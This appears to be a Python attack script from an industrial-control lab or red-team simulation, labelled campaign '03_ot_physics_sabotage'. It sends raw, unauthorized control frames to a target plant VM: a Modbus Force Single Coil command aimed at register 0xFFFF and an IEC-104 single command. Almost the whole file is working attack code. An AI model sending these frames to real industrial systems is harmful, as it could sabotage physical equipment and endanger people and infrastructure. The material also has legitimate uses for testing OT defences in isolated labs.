import socket


def run(vm3_ip: str = "10.50.0.30", modbus_port: int = 5020, iec104_port: int = 2404) -> dict:
    """Sends unauthorized Modbus Force-Single-Coil & IEC-104 control commands to VM-3 OT plant."""
    results = {}
    # Modbus TCP Force Single Coil (FC=0x05) targeting illegal register 0xFFFF
    modbus_frame = bytes.fromhex("0001000000060105ffffff00")
    try:
        with socket.create_connection((vm3_ip, modbus_port), timeout=3) as s:
            s.sendall(modbus_frame)
            results["modbus_reply"] = s.recv(512).decode(errors="replace").strip()
    except Exception as exc:
        results["modbus_error"] = str(exc)

    # IEC-104 APCI frame carrying unauthorized single command
    iec_frame = bytes.fromhex("680e000000002d010600010001000001")
    try:
        with socket.create_connection((vm3_ip, iec104_port), timeout=3) as s:
            s.sendall(iec_frame)
            results["iec104_reply"] = s.recv(512).decode(errors="replace").strip()
    except Exception as exc:
        results["iec104_error"] = str(exc)

    return {"campaign": "03_ot_physics_sabotage", **results}
